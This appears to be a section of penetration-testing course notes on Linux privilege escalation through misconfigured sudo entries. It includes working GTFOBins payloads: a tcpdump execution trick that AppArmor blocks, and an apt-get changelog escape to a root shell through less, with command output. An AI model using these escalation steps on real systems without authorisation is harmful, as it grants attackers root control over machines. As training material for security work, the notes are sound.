
## 🔐 8.4.2 Abusing `sudo`

### 🎯 Learning Objectives
- Enumerate allowed `sudo` commands with `sudo -l`
- Abuse misconfigured `sudoers` entries for privilege escalation
- Understand AppArmor restrictions

---

### 🔍 Enumerating `sudo` Permissions

```bash
sudo -l
```

📌 Output:
```
User joe may run the following commands:
  /usr/bin/crontab -l
  /usr/sbin/tcpdump
  /usr/bin/apt-get
```

---

### 🚫 Attempting to Exploit `tcpdump`

#### GTFOBins Payload Attempt:
```bash
COMMAND='id'
TF=$(mktemp)
echo "$COMMAND" > $TF
chmod +x $TF
sudo tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z $TF -Z root
```

❌ Output:
```
compress_savefile: execlp(/tmp/tmp.XXXXXX, /dev/null) failed: Permission denied
```

### 📜 Investigating Logs for Denial

```bash
cat /var/log/syslog | grep tcpdump
```

📌 Output:
```
apparmor="DENIED" ... profile="/usr/sbin/tcpdump" ... requested_mask="x" denied_mask="x"
```

✅ **Cause:** AppArmor is blocking our exploit attempt.

---

### 🛡️ Checking AppArmor Status

```bash
sudo su -
aa-status
```

📌 Output shows `tcpdump` is **protected by AppArmor**:
```
/usr/sbin/tcpdump
...
```

---

### ✅ Escalating via `apt-get`

#### GTFOBins Payload:
```bash
sudo apt-get changelog apt
```

Once in `less`, spawn shell:
```
!/bin/sh
```

📌 Output:
```bash
# id
uid=0(root) gid=0(root)
```

---

### 🧠 Summary

| Command     | Escalation Potential | Result                  |
|-------------|----------------------|-------------------------|
| `crontab -l` | Read-only            | ❌ No escalation        |
| `tcpdump`    | File execution       | ❌ Blocked by AppArmor  |
| `apt-get`    | External program call | ✅ Shell via `less`     |

---

### 📚 References
- [GTFOBins – tcpdump](https://gtfobins.github.io/gtfobins/tcpdump/)
- [GTFOBins – apt-get](https://gtfobins.github.io/gtfobins/apt-get/)
- `aa-status`, `/var/log/syslog`, `sudo -l`

---

### ⚠️ Note
AppArmor and SELinux can break many sudo abuses. If a command fails, always **check logs** and **mandatory access control** configurations.

Next up → Linux Kernel Exploits.
